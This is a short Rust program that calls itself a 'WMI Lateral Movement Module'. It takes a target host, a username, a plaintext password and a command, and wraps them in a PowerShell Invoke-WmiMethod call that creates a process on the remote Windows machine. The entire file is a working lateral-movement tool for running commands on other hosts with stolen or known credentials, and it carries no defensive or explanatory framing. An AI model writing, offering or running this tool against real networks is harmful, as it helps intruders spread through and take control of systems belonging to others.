use std::env;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 5 {
        println!("WMI Lateral Movement Module");
        println!("Usage: wmi exec <target> <user> <pass> <command>");
        return;
    }

    let target = &args[2];
    let user = &args[3];
    let pass = &args[4];
    let cmd = args[5..].join(" ");

    match args[1].as_str() {
        "exec" => wmi_exec(target, user, pass, &cmd),
        _ => println!("[!] Unknown option: {}", args[1]),
    }
}

fn wmi_exec(target: &str, user: &str, pass: &str, command: &str) {
    println!("[*] Attempting WMI execution on {} as {}...", target, user);

    let ps_cmd = format!(
        "$pass = ConvertTo-SecureString '{}' -AsPlainText -Force; $cred = New-Object System.Management.Automation.PSCredential('{}', $pass); Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList '{}' -ComputerName {} -Credential $cred",
        pass, user, command, target
    );
    
    let output = std::process::Command::new("powershell.exe")
        .arg("-NoProfile")
        .arg("-Command")
        .arg(&ps_cmd)
        .output();

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            if out.status.success() {
                println!("[+] Execution successful!\n{}", stdout);
            } else {
                println!("[!] Execution failed:\n{}{}", stdout, stderr);
            }
        }
        Err(e) => println!("[!] PowerShell execution failed: {}", e),
    }
}
